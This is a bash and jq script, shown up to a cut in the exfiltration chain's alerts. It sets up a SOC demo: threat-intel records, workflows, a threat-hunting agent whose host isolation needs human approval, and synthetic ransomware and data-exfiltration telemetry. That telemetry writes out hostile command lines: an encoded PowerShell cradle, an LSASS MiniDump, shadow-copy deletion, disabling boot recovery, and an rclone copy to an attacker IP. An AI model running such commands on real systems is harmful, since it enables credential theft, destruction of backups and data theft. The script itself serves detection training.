#!/usr/bin/env bash
# Security demo (prefix wf-sec, label "security"): from Attack Discovery to a confirmed attack.
#
# Usage: ./demo.sh security <command> [options]
#   setup                  creates the threat intel index, the wf-sec-attack-analyzer workflow, 3 supporting workflows (case, isolation request, approval), 3 Agent Builder tools (case, isolation plus an ES|QL threat-intel lookup) and the wf-sec-hunter agent
#   data [--chains C] [--noise-alerts N] [--no-prebuilt] [--keep-prebuilt]         loads the attack alerts and events (Attack Discovery is run by hand)
#   data --cleanup         removes the loaded alerts and events
#   cleanup                removes everything the demo created: objects, alerts and events
#


# ---------------------------------------------------------------- setup
security_setup() {
  preflight
  setup_sec

  # Local threat intelligence: replaces an external service (e.g. VirusTotal).
  # Indicators chosen to match the skill's ransomwareChain scenario: C2 203.0.113.42 and beacon.exe.
  log "Index wf-sec-threat-intel (demo feed) [label: $LABEL_SEC]"
  es DELETE "/wf-sec-threat-intel"; ok || [ "$HTTP_STATUS" = 404 ] || must "index deletion"
  es PUT "/wf-sec-threat-intel" "{\"mappings\":{\"_meta\":{\"labels\":[\"$LABEL_SEC\"],\"demo\":\"wf-sec\"},\"properties\":{
    \"indicator\":{\"type\":\"keyword\"},\"type\":{\"type\":\"keyword\"},\"verdict\":{\"type\":\"keyword\"},
    \"threat_family\":{\"type\":\"keyword\"},\"source\":{\"type\":\"keyword\"},\"first_seen\":{\"type\":\"date\"},\"description\":{\"type\":\"text\"}}}}"
  must "index wf-sec-threat-intel"
  local tmp; tmp=$(mktemp)
  cat > "$tmp" <<'NDJSON'
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"203.0.113.42","type":"ip","verdict":"malicious","threat_family":"demo-c2","source":"wf-sec demo feed","first_seen":"2026-10-01T00:00:00Z","description":"Command and control server contacted by the beacon.exe implant"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"beacon.exe","type":"file_name","verdict":"malicious","threat_family":"demo-c2","source":"wf-sec demo feed","first_seen":"2026-10-01T00:00:00Z","description":"Implant dropped in C:\\ProgramData and used for C2 beaconing and file encryption"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"198.51.100.5","type":"ip","verdict":"suspicious","threat_family":"scanner","source":"wf-sec demo feed","first_seen":"2026-09-15T00:00:00Z","description":"Address seen in internet-wide scanning"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"198.51.100.77","type":"ip","verdict":"malicious","threat_family":"demo-exfil","source":"wf-sec demo feed","first_seen":"2026-11-02T00:00:00Z","description":"Attacker-controlled storage endpoint used as staging server for data exfiltration"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"rclone","type":"file_name","verdict":"suspicious","threat_family":"exfil-tool","source":"wf-sec demo feed","first_seen":"2026-01-01T00:00:00Z","description":"Legitimate sync utility, frequently abused to copy data to external cloud storage"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"203.0.113.99","type":"ip","verdict":"malicious","threat_family":"demo-webshell","source":"wf-sec demo feed","first_seen":"2026-11-20T00:00:00Z","description":"Address exploiting public web applications; receives reverse shells and SSH tunnels (webshell, pivot and cloudbreach chains)"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"203.0.113.150","type":"ip","verdict":"malicious","threat_family":"demo-phishing","source":"wf-sec demo feed","first_seen":"2026-12-01T00:00:00Z","description":"Server hosting HTA payloads delivered by phishing emails"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"198.51.100.200","type":"ip","verdict":"malicious","threat_family":"cred-stuffing","source":"wf-sec demo feed","first_seen":"2026-12-05T00:00:00Z","description":"Infrastructure used for credential stuffing and mailbox takeover against Microsoft 365"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"shell.php","type":"file_name","verdict":"malicious","threat_family":"demo-webshell","source":"wf-sec demo feed","first_seen":"2026-11-20T00:00:00Z","description":"Web shell dropped in the upload directory of a web server"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"mimikatz.exe","type":"file_name","verdict":"malicious","threat_family":"cred-theft","source":"wf-sec demo feed","first_seen":"2026-01-01T00:00:00Z","description":"Credential theft tool: LSASS dump, DCSync, pass-the-hash"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"Rubeus.exe","type":"file_name","verdict":"malicious","threat_family":"cred-theft","source":"wf-sec demo feed","first_seen":"2026-01-01T00:00:00Z","description":"Kerberos abuse toolkit: Kerberoasting, ticket forging"}
{"index":{"_index":"wf-sec-threat-intel"}}
{"indicator":"192.0.2.10","type":"ip","verdict":"benign","threat_family":"","source":"wf-sec demo feed","first_seen":"2026-01-01T00:00:00Z","description":"Corporate gateway"}
NDJSON
  es_bulk "/_bulk?refresh=wait_for" "$tmp"; must "bulk wf-sec-threat-intel"; bulk_ok; rm -f "$tmp"

  # Workflows used by the agent as tools
  for w in wf-sec-aitool-open-case wf-sec-aitool-isolate-approval wf-sec-aitool-isolate-host; do
    deploy_workflow "$w" "$ROOT/workflows/$w.yaml"
  done

  log "Agent Builder tools (workflow type) [tag: $LABEL_SEC]"
  mk_tool() { # id workflow description
    upsert_tool "$1" "$(jq -n --arg id "$1" --arg d "$3" --arg w "$(workflow_id "$2")" --arg l "$LABEL_SEC" \
      '{id:$id,type:"workflow",description:$d,tags:[$l,"wf-sec"],configuration:{workflow_id:$w}}')"
  }
  # Enrichment is a plain query: a native ES|QL tool, no workflow needed
  upsert_tool wf-sec-esql-enrich-indicator "$(jq -n --arg l "$LABEL_SEC" '{id:"wf-sec-esql-enrich-indicator",type:"esql",
    description:"Look up an indicator (an external IP address or a suspicious file name) in the local threat intelligence index and return its verdict, threat family and source. Use it for every external IP and suspicious file name found in the attack.",
    tags:[$l,"wf-sec"],
    configuration:{query:"FROM wf-sec-threat-intel | WHERE indicator == ?indicator | KEEP indicator, type, verdict, threat_family, source, first_seen, description | LIMIT 5",
      params:{indicator:{type:"string",description:"The IP address or file name to look up"}}}}')"
  mk_tool wf-sec-aitool-open-case wf-sec-aitool-open-case "Open a high-severity security case for a confirmed attack. Inputs: a short title and a description with the evidence. Returns case_id and case_url: quote the case_url in the SOC notification and in the final summary."
  mk_tool wf-sec-aitool-isolate-host wf-sec-aitool-isolate-host "Request host isolation. It returns at once with status pending_approval: a human approves or declines by email in the background and the outcome is notified by email, so do not wait for it. Use only when the attack is confirmed and the host is still active."

  log "Agent wf-sec-hunter [label: $LABEL_SEC]"
  local INSTR="You are a SOC threat hunter. Given an Attack Discovery, look up every external IP address and suspicious file name with the enrichment tool, search related activity on the affected hosts with ES|QL, and decide whether the attack is confirmed. If confirmed, open a case and, if the host is still active, request isolation (the tool returns pending_approval at once: a human decides by email, do not wait). Finish with a 5-line executive summary for the CISO that quotes the case_url returned by the case tool and says that the isolation is pending human approval."
  upsert_agent wf-sec-hunter "$(jq -n --arg i "$INSTR" --arg l "$LABEL_SEC" '{
    id: "wf-sec-hunter", name: "Hunter",
    description: "SOC threat hunter: investigates an Attack Discovery, opens the case, requests isolation.",
    labels: [$l, "wf-sec"],
    configuration: { instructions: $i,
      tools: [ { tool_ids: ["wf-sec-esql-enrich-indicator","wf-sec-aitool-open-case","wf-sec-aitool-isolate-host",
        "platform.core.generate_esql","platform.core.execute_esql","platform.core.get_index_mapping"] } ] } }')"

  deploy_workflow wf-sec-attack-analyzer "$ROOT/workflows/wf-sec-attack-analyzer.yaml"

  echo
  log "Next: ./demo.sh security data (loads the attack data; then run Attack Discovery from the UI)"
  todo "Then, on the attack in Security > Attack Discovery, run Take action > Run workflow -> Attack Analyzer."
}

# ---------------------------------------------------------------- data (attack events and alerts)
# Ransomware chain on host app-staging-03 (user dave, C2 203.0.113.42, beacon.exe): 14 endpoint events and 6 synthetic alerts (--noise-alerts N adds unrelated background alerts)
# written straight into the space's alerts index. Everything carries the marker below, so `data --cleanup` removes it.
SAMPLE_MARKER="wf-sec-sample-data"
# The endpoint network index does not map `tags`, so events are also found by the fictional host names of the demo
SAMPLE_HOSTS="app-staging-03 fin-db-01 web-02 dmz-web-05 ws-eng-12 adm-ws-03 k8s-node-03 fin-laptop-12 entra-sync-01 bastion-01"
SAMPLE_INDICES="logs-system.auth-default,logs-endpoint.events.process-default,logs-endpoint.events.network-default,logs-endpoint.events.file-default"

# jq program: prints the NDJSON bulk body. Args: $space $ecs $ver $marker $aidx $nalerts (number of background alerts to add) $chains $rules
_sample_jq() { cat <<'JQ'
# --- timeline: everything falls in the last 12 hours. `at($start; $off)` = "$start seconds ago, plus $off seconds".
# Each chain starts at a different time; inside a chain the steps follow in order, with a short delay when a tool acts by itself
# (a few seconds) and a long one when a human is in the loop (minutes to hours: an operator typing, a user clicking, offline password cracking).
# Alerts are written 60 s after the event that triggers them (the rule run delay).
def at($s; $o): ((now - $s + $o) | todate);
# Ransomware chain: starts about 10.5 h ago. Event times, in seconds from the start (the 3rd step is the operator coming back after the C2 is up, the 7th is the pause before encryption)
def tse(i): at(38000; [0,8,11,1511,1571,1581,5200,5205,5230,5245,5262,5280,5300,5330,1600][i]);
def tsa(i): at(38000; [8,11,1511,5200,5230,5330][i] + 60);
def ent: {explorer:"d0a1b2c3-0001-4aaa-bbbb-000000000001",winword:"d0a1b2c3-0002-4aaa-bbbb-000000000002",
  powershell:"d0a1b2c3-0003-4aaa-bbbb-000000000003",rundll32:"d0a1b2c3-0004-4aaa-bbbb-000000000004",
  beacon:"d0a1b2c3-0005-4aaa-bbbb-000000000005",vssadmin:"d0a1b2c3-0006-4aaa-bbbb-000000000006",
  bcdedit:"d0a1b2c3-0007-4aaa-bbbb-000000000007"};
# --- host inventory: every host is an on-prem VMware virtual machine (datacenter dc-milano-1 / dc-roma-1), with the fields the Kibana host panel shows ---
def vm($name; $hid; $ip; $mac; $fam; $osname; $osver; $plat; $kernel; $dc; $cluster; $vmid; $size; $dom): {host:{name:$name, hostname:$name, id:$hid, ip:$ip, mac:$mac,
    architecture:"x86_64", type:"virtual machine", os:{type:(if $fam == "windows" then "windows" else "linux" end), family:$fam, name:$osname, version:$osver, platform:$plat, kernel:$kernel}}
    + (if $dom != "" then {domain:$dom} else {} end),
  cloud:{provider:"vmware", region:$dc, availability_zone:$cluster, instance:{id:$vmid, name:$name}, machine:{type:$size}, service:{name:"vSphere"}}};
def inv: {
  "app-staging-03": vm("app-staging-03";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0003";["10.0.0.50"];["00:50:56:a1:03:01"];"windows";"Windows Server 2022 Datacenter";"10.0.20348.2700";"windows";"10.0.20348.2700";"dc-milano-1";"cluster-staging";"vm-2103";"vmware-vm-4vcpu-16gb";"corp.example.local"),
  "fin-db-01":      vm("fin-db-01";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0101";["10.20.1.11","10.20.101.11"];["00:50:56:a1:01:11"];"debian";"Ubuntu";"22.04.5 LTS (Jammy Jellyfish)";"ubuntu";"5.15.0-122-generic";"dc-milano-1";"cluster-prod-db";"vm-1011";"vmware-vm-8vcpu-64gb";""),
  "web-02":         vm("web-02";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0202";["10.20.2.12"];["00:50:56:a1:02:12"];"debian";"Ubuntu";"22.04.5 LTS (Jammy Jellyfish)";"ubuntu";"5.15.0-122-generic";"dc-milano-1";"cluster-prod-web";"vm-1112";"vmware-vm-4vcpu-8gb";""),
  "dmz-web-05":     vm("dmz-web-05";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0305";["172.16.10.25"];["00:50:56:a1:03:25"];"debian";"Debian GNU/Linux";"12 (bookworm)";"debian";"6.1.0-25-amd64";"dc-roma-1";"cluster-dmz";"vm-3025";"vmware-vm-2vcpu-4gb";""),
  "ws-eng-12":      vm("ws-eng-12";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0412";["10.30.4.112"];["00:50:56:a1:04:12"];"windows";"Windows 11 Enterprise";"10.0.22631.4460";"windows";"10.0.22631.4460";"dc-milano-1";"cluster-vdi";"vm-4112";"vmware-vdi-2vcpu-8gb";"corp.example.local"),
  "adm-ws-03":      vm("adm-ws-03";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0503";["10.30.9.103"];["00:50:56:a1:05:03"];"windows";"Windows 11 Enterprise";"10.0.22631.4460";"windows";"10.0.22631.4460";"dc-milano-1";"cluster-vdi";"vm-4203";"vmware-vdi-2vcpu-8gb";"corp.example.local"),
  "k8s-node-03":    vm("k8s-node-03";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0603";["10.20.6.43"];["00:50:56:a1:06:43"];"debian";"Ubuntu";"22.04.5 LTS (Jammy Jellyfish)";"ubuntu";"5.15.0-122-generic";"dc-roma-1";"cluster-k8s";"vm-5043";"vmware-vm-16vcpu-64gb";""),
  "fin-laptop-12":  vm("fin-laptop-12";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0712";["10.30.5.212"];["00:50:56:a1:07:12"];"windows";"Windows 11 Enterprise";"10.0.22631.4460";"windows";"10.0.22631.4460";"dc-milano-1";"cluster-vdi";"vm-4312";"vmware-vdi-2vcpu-8gb";"corp.example.local"),
  "entra-sync-01":  vm("entra-sync-01";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0801";["10.20.8.5"];["00:50:56:a1:08:05"];"windows";"Windows Server 2022 Standard";"10.0.20348.2700";"windows";"10.0.20348.2700";"dc-milano-1";"cluster-prod-infra";"vm-1805";"vmware-vm-4vcpu-16gb";"corp.example.local"),
  "bastion-01":     vm("bastion-01";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d0901";["10.20.9.2","172.16.10.2"];["00:50:56:a1:09:02"];"redhat";"Red Hat Enterprise Linux";"9.4 (Plow)";"rhel";"5.14.0-427.el9.x86_64";"dc-roma-1";"cluster-dmz";"vm-3002";"vmware-vm-2vcpu-4gb";""),
  "web-01":         vm("web-01";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d1001";["10.20.2.11"];["00:50:56:a1:02:11"];"debian";"Ubuntu";"22.04.5 LTS (Jammy Jellyfish)";"ubuntu";"5.15.0-122-generic";"dc-milano-1";"cluster-prod-web";"vm-1111";"vmware-vm-4vcpu-8gb";""),
  "db-01":          vm("db-01";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d1101";["10.20.1.10"];["00:50:56:a1:01:10"];"redhat";"Red Hat Enterprise Linux";"9.4 (Plow)";"rhel";"5.14.0-427.el9.x86_64";"dc-milano-1";"cluster-prod-db";"vm-1010";"vmware-vm-8vcpu-64gb";""),
  "hr-laptop-07":   vm("hr-laptop-07";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d1207";["10.30.6.107"];["00:50:56:a1:12:07"];"windows";"Windows 11 Enterprise";"10.0.22631.4460";"windows";"10.0.22631.4460";"dc-roma-1";"cluster-vdi";"vm-4407";"vmware-vdi-2vcpu-8gb";"corp.example.local"),
  "build-04":       vm("build-04";"4a1c7e10-5b2d-4f60-9c11-0a1b2c3d1304";["10.20.7.14"];["00:50:56:a1:13:14"];"debian";"Ubuntu";"24.04.1 LTS (Noble Numbat)";"ubuntu";"6.8.0-48-generic";"dc-roma-1";"cluster-ci";"vm-5114";"vmware-vm-8vcpu-32gb";"")
};
def hostobj($n): inv[$n].host;
def cloudobj($n): inv[$n].cloud;
def host: hostobj("app-staging-03");
def agent: {id:"e5f6a7b8-agent-staging-03", type:"endpoint"};
def winpath: "C:\\Windows\\System32\\";
# --- events (ECS, nested) ---
def ep($ds; $cat; $type; $action): {"ecs":{"version":$ecs}, event:{kind:"event", module:"endpoint", dataset:"endpoint.events.\($ds)",
  category:[$cat], type:$type, action:$action}, host:host, cloud:cloudobj("app-staging-03"), agent:agent, user:{name:"dave"}, tags:[$marker],
  data_stream:{type:"logs", dataset:"endpoint.events.\($ds)", namespace:"default"}};
def proc($i; $name; $exe; $eid; $pid; $args; $cmd; $pname; $peid; $ppid): ep("process";"process";["start"];"exec")
  + {"@timestamp":tse($i), process:({name:$name, executable:$exe, entity_id:$eid, pid:$pid, args:$args, command_line:$cmd,
     parent:{name:$pname, entity_id:$peid, pid:$ppid}} | with_entries(select(.value != null)))};
def fileev($i; $type; $action; $fname; $fpath; $pname; $eid; $pid): ep("file";"file";[$type];$action)
  + {"@timestamp":tse($i), file:{name:$fname, path:$fpath, extension:($fname|split(".")|last)}, process:{name:$pname, entity_id:$eid, pid:$pid}};
def events: [
  proc(0;"WINWORD.EXE";"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE";ent.winword;4120;["C:\\Users\\dave\\Downloads\\Invoice_Q4_2025.docm"];"WINWORD.EXE C:\\Users\\dave\\Downloads\\Invoice_Q4_2025.docm";"explorer.exe";ent.explorer;1024),
  proc(1;"powershell.exe";winpath+"WindowsPowerShell\\v1.0\\powershell.exe";ent.powershell;7832;["-WindowStyle","Hidden","-EncodedCommand","SQBFAFgAKAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"];"powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA...";"WINWORD.EXE";ent.winword;4120),
  (ep("network";"network";["connection","start"];"connection_attempted") + {"@timestamp":tse(2), process:{name:"powershell.exe",entity_id:ent.powershell,pid:7832},
    source:{ip:"10.0.0.50"}, destination:{ip:"203.0.113.42",port:443}, network:{transport:"tcp",direction:"egress"}}),
  proc(3;"rundll32.exe";winpath+"rundll32.exe";ent.rundll32;9104;["C:\\Windows\\System32\\comsvcs.dll,MiniDump","656","C:\\ProgramData\\lsass.dmp","full"];"rundll32.exe C:\\Windows\\System32\\comsvcs.dll,MiniDump 656 C:\\ProgramData\\lsass.dmp full";"powershell.exe";ent.powershell;7832),
  fileev(4;"creation";"creation";"beacon.exe";"C:\\ProgramData\\beacon.exe";"powershell.exe";ent.powershell;7832),
  proc(5;"beacon.exe";"C:\\ProgramData\\beacon.exe";ent.beacon;11240;null;null;"powershell.exe";ent.powershell;7832),
  proc(6;"vssadmin.exe";winpath+"vssadmin.exe";ent.vssadmin;12004;["delete","shadows","/all","/quiet"];"vssadmin.exe delete shadows /all /quiet";"beacon.exe";ent.beacon;11240),
  proc(7;"bcdedit.exe";winpath+"bcdedit.exe";ent.bcdedit;12200;["/set","{default}","recoveryenabled","no"];"bcdedit.exe /set {default} recoveryenabled no";"beacon.exe";ent.beacon;11240)
] + [ ["document1.docx.encrypted","budget.xlsx.encrypted","presentation.pptx.encrypted","database.mdb.encrypted","report.pdf.encrypted"]
      | to_entries[] | . as $e | fileev(8 + $e.key;"change";"modification";$e.value;"C:\\Users\\dave\\Documents\\\($e.value)";"beacon.exe";ent.beacon;11240) ]
  + [ fileev(13;"creation";"creation";"README_RESTORE_FILES.txt";"C:\\Users\\dave\\Desktop\\README_RESTORE_FILES.txt";"beacon.exe";ent.beacon;11240) ]
  # lateral movement: with the dumped credentials the operator opens an RDP session from app-staging-03 to the admin workstation adm-ws-03 (campaign continues in the `critical` chain)
  + [ (ep("network";"network";["connection","start"];"connection_attempted") + {"@timestamp":tse(14), process:{name:"mstsc.exe",entity_id:ent.powershell,pid:7832},
      source:{ip:"10.0.0.50"}, destination:{ip:"10.30.9.103",port:3389}, network:{transport:"tcp",direction:"egress"}}) ];
# --- alerts ---
# valid UUID (8-4-4-4-12 digits): Kibana rejects anything else when the rule link is opened
def uuid($i; $k): "\((now|floor|tostring)[2:10])-0000-4000-a000-\(("000000000000" + (($i * 10 + $k)|tostring))[-12:])";
def alert($i; $rule; $rid; $sev; $risk; $desc; $tactic; $tech; $src; $msg):
  tsa($i) as $t | {"@timestamp":$t, ecs:{version:$ecs},
    event:({kind:"signal"} + $src.event), message:$msg,
    kibana:{alert:{rule:{name:$rule, rule_id:$rid, uuid:uuid($i;0), rule_type_id:"siem.queryRule", type:"query", category:"Custom Query Rule",
        description:$desc, producer:"siem", consumer:"siem", tags:["Sample Data","Attack Simulation"], revision:1, parameters:{}, execution:{uuid:uuid($i;1)}},
      status:"active", workflow_status:"open", workflow_tags:[], severity:$sev, risk_score:$risk, depth:1,
      reason:"\($src.process.name // $rule) event by dave on app-staging-03", original_time:$t, uuid:uuid($i;2), url:"", start:$t, time_range:{gte:$t},
      ancestors:[{id:uuid($i;3), type:"event", index:"logs-endpoint.events-default", depth:0}]},
      space_ids:[$space], version:$ver},
    threat:[{framework:"MITRE ATT&CK", tactic:($tactic + {reference:"https://attack.mitre.org/tactics/\($tactic.id)/"}),
      technique:[$tech + {reference:"https://attack.mitre.org/techniques/\($tech.id|sub("\\.";"/"))/"}]}],
    host:host, cloud:cloudobj("app-staging-03"), agent:agent, user:{name:"dave"}} + ($src | del(.event));
def alerts: [
  alert(0;"Suspicious Macro Execution from Office Application";"sample-macro-execution";"high";73;
    "A Microsoft Office application spawned a suspicious child process, indicating possible macro-based malware delivery.";
    {id:"TA0001",name:"Initial Access"};{id:"T1566",name:"Phishing"};
    {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"powershell.exe",entity_id:ent.powershell,pid:7832,
      command_line:"powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA...", parent:{name:"WINWORD.EXE",entity_id:ent.winword,pid:4120}}};
    "PowerShell spawned by Word with encoded command - likely macro payload"),
  alert(1;"C2 Beacon - Outbound Connection to Known Bad IP";"sample-c2-beacon";"critical";99;
    "A process established a network connection to a known command-and-control server.";
    {id:"TA0011",name:"Command and Control"};{id:"T1071",name:"Application Layer Protocol"};
    {event:{category:["network"],action:"connection_attempted",module:"endpoint"}, process:{name:"powershell.exe",entity_id:ent.powershell,pid:7832},
      destination:{ip:"203.0.113.42",port:443}};
    "Outbound C2 connection from PowerShell to 203.0.113.42:443"),
  alert(2;"Credential Dumping via LSASS Memory";"sample-lsass-dump-ransomware";"critical";99;
    "LSASS memory was dumped using rundll32.exe and comsvcs.dll, a common technique to extract credentials for lateral movement during a ransomware attack.";
    {id:"TA0006",name:"Credential Access"};{id:"T1003",name:"OS Credential Dumping"};
    {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"rundll32.exe",entity_id:ent.rundll32,pid:9104,
      executable:winpath+"rundll32.exe", command_line:"rundll32.exe C:\\Windows\\System32\\comsvcs.dll,MiniDump 656 C:\\ProgramData\\lsass.dmp full",
      parent:{name:"powershell.exe",entity_id:ent.powershell,pid:7832}}};
    "LSASS memory dumped via rundll32/comsvcs.dll for credential theft"),
  alert(3;"Volume Shadow Copy Deletion";"sample-shadow-copy-deletion";"critical";99;
    "Volume shadow copies were deleted, a common precursor to ransomware encryption to prevent recovery.";
    {id:"TA0040",name:"Impact"};{id:"T1490",name:"Inhibit System Recovery"};
    {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"vssadmin.exe",entity_id:ent.vssadmin,pid:12004,
      executable:winpath+"vssadmin.exe", command_line:"vssadmin.exe delete shadows /all /quiet", parent:{name:"beacon.exe",entity_id:ent.beacon,pid:11240}}};
    "Shadow copies deleted via vssadmin - ransomware preparation"),
  alert(4;"Ransomware - Mass File Encryption Detected";"sample-file-encryption";"critical";99;
    "A process modified multiple files adding an encryption extension, characteristic of ransomware activity.";
    {id:"TA0040",name:"Impact"};{id:"T1486",name:"Data Encrypted for Impact"};
    {event:{category:["file"],type:["change"],action:"modification",module:"endpoint"}, process:{name:"beacon.exe",entity_id:ent.beacon,pid:11240},
      file:{name:"document1.docx.encrypted",path:"C:\\Users\\dave\\Documents\\document1.docx.encrypted"}};
    "Mass file encryption detected - 5+ files renamed with .encrypted extension by beacon.exe"),
  alert(5;"Ransomware Note Created";"sample-ransom-note";"critical";99;
    "A ransom note file was created on the desktop, confirming ransomware execution.";
    {id:"TA0040",name:"Impact"};{id:"T1486",name:"Data Encrypted for Impact"};
    {event:{category:["file"],type:["creation"],action:"creation",module:"endpoint"}, process:{name:"beacon.exe",entity_id:ent.beacon,pid:11240},
      file:{name:"README_RESTORE_FILES.txt",path:"C:\\Users\\dave\\Desktop\\README_RESTORE_FILES.txt"}};
    "Ransom note README_RESTORE_FILES.txt dropped on desktop")
];
# --- extra alerts (only with --noise-alerts N): unrelated alerts on other hosts, so the attack chains must be found among them ---
def extra($k): ["Unusual DNS Activity","Unusual DNS Request to Suspicious Top Level Domain","Local Scheduled Task Creation","Potential Linux Tunneling and/or Port Forwarding","Cron Job Created or Modified","Potential Internal Linux SSH Brute Force Detected"] as $names
  | at(120 + (($k * 7919 + 1234) % 42600); 0) as $t | $names[$k % 6] as $rule | (["web-01","web-02","db-01","hr-laptop-07","build-04"][$k % 5]) as $h
  | (["alice","bob","carol","erin","frank"][$k % 5]) as $u | (["low","medium"][$k % 2]) as $sev | {"@timestamp":$t, ecs:{version:$ecs},
    event:{kind:"signal",category:["process"],module:"endpoint"}, message:"\($rule) on \($h)",
    kibana:{alert:{rule:{name:$rule, rule_id:"sample-extra-\($k % 6)", uuid:uuid(100 + $k;0), rule_type_id:"siem.queryRule", type:"query", category:"Custom Query Rule",
        description:"Background alert generated by the demo (not part of the attack).", producer:"siem", consumer:"siem", tags:["Sample Data","Background Noise"], revision:1, parameters:{}, execution:{uuid:uuid(100 + $k;1)}},
      status:"active", workflow_status:"open", workflow_tags:[], severity:$sev, risk_score:(if $sev == "low" then 21 else 47 end), depth:1,
      reason:"\($rule) by \($u) on \($h)", original_time:$t, uuid:uuid(100 + $k;2), url:"", start:$t, time_range:{gte:$t},
      ancestors:[{id:uuid(100 + $k;3), type:"event", index:"logs-endpoint.events-default", depth:0}]},
      space_ids:[$space], version:$ver},
    host:hostobj($h), cloud:cloudobj($h), agent:{id:"agent-\($h)", type:"endpoint"}, user:{name:$u}};
# --- chains 2 to 10: generic helpers with a context $c = {host, agent, user, start (seconds ago), uid, te (event times, seconds from start), ta (alert times)} ---
def ctx($h; $os; $u; $start; $uid; $te; $ta): {host:hostobj($h), cloud:cloudobj($h), agent:{id:"agent-\($h)", type:"endpoint"}, user:{name:$u}, start:$start, uid:$uid, te:$te, ta:$ta};
def cev($c; $i; $mod; $ds; $cat; $type; $action; $extra): {"@timestamp":at($c.start; $c.te[$i]), ecs:{version:$ecs},
  event:{kind:"event", module:$mod, dataset:$ds, category:[$cat], type:$type, action:$action}, host:$c.host, cloud:$c.cloud, agent:$c.agent, user:$c.user, tags:[$marker],
  data_stream:{type:"logs", dataset:$ds, namespace:"default"}} + $extra;
def cproc($c; $i; $name; $cmd; $pname): cev($c; $i; "endpoint"; "endpoint.events.process"; "process"; ["start"]; "exec";
  {process:{name:$name, pid:(3000 + $c.uid * 100 + $i), command_line:$cmd, parent:{name:$pname}}});
def cfile($c; $i; $pname; $path): cev($c; $i; "endpoint"; "endpoint.events.file"; "file"; ["creation"]; "creation";
  {file:{name:($path|split("/")|last), path:$path}, process:{name:$pname}});
def cnet($c; $i; $pname; $dip; $port): cev($c; $i; "endpoint"; "endpoint.events.network"; "network"; ["connection","start"]; "connection_attempted";
  {process:{name:$pname}, source:{ip:$c.host.ip[0]}, destination:{ip:$dip, port:$port}, network:{transport:"tcp", direction:"egress"}});
def cauth($c; $i; $outcome; $sip): cev($c; $i; "system"; "system.auth"; "authentication"; ["start"]; "logged-in";
  {source:{ip:$sip}}) | .event.outcome = $outcome;
def cal($c; $i; $rule; $rid; $sev; $risk; $desc; $tactic; $tech; $src; $msg):
  at($c.start; $c.ta[$i] + 60) as $t | uuid(200 + $c.uid * 10 + $i; 0) as $u0 | {"@timestamp":$t, ecs:{version:$ecs},
    event:({kind:"signal"} + $src.event), message:$msg,
    kibana:{alert:{rule:{name:$rule, rule_id:$rid, uuid:$u0, rule_type_id:"siem.queryRule", type:"query", category:"Custom Query Rule",
        description:$desc, producer:"siem", consumer:"siem", tags:["Sample Data","Attack Simulation"], revision:1, parameters:{}, execution:{uuid:uuid(200 + $c.uid * 10 + $i; 1)}},
      status:"active", workflow_status:"open", workflow_tags:[], severity:$sev, risk_score:$risk, depth:1,
      reason:"\($rule) by \($c.user.name) on \($c.host.name)", original_time:$t, uuid:uuid(200 + $c.uid * 10 + $i; 2), url:"", start:$t, time_range:{gte:$t},
      ancestors:[{id:uuid(200 + $c.uid * 10 + $i; 3), type:"event", index:"logs-endpoint.events-default", depth:0}]},
      space_ids:[$space], version:$ver},
    threat:[{framework:"MITRE ATT&CK", tactic:($tactic + {reference:"https://attack.mitre.org/tactics/\($tactic.id)/"}),
      technique:[$tech + {reference:"https://attack.mitre.org/techniques/\($tech.id|sub("\\.";"/"))/"}]}],
    host:$c.host, cloud:$c.cloud, agent:$c.agent, user:$c.user} + ($src | del(.event));

# Chain 2: data exfiltration. Host fin-db-01 (linux), user carol: DB dump -> archive -> rclone to 198.51.100.77 -> cleanup
def exfil_ctx: ctx("fin-db-01"; "linux"; "carol"; 27500; 1; [0,40,340,360,1260,1265,1865,3065,-90]; [0,360,1260,1865,3065]);
def exfil: exfil_ctx as $c | {
  events: [
    cproc($c;0;"mysqldump";"mysqldump --all-databases --single-transaction -u root";"bash"),
    cfile($c;1;"mysqldump";"/tmp/.cache/customers_full.sql"),
    cproc($c;2;"tar";"tar czf /tmp/.cache/archive.tar.gz /tmp/.cache/customers_full.sql";"bash"),
    cfile($c;3;"tar";"/tmp/.cache/archive.tar.gz"),
    cproc($c;4;"rclone";"rclone copy /tmp/.cache/archive.tar.gz remote:backup-bucket --transfers 8";"bash"),
    cnet($c;5;"rclone";"198.51.100.77";443),
    (cnet($c;6;"rclone";"198.51.100.77";443) | .network.bytes = 2576980377),
    cproc($c;7;"shred";"shred -u /tmp/.cache/archive.tar.gz /tmp/.cache/customers_full.sql";"bash"),
    cauth($c;8;"success";"10.20.2.12")
  ],
  alerts: [
    cal($c;0;"Sensitive Database Dump";"sample-db-dump";"high";73;
      "A full database dump was created by a command line client outside of the backup schedule.";
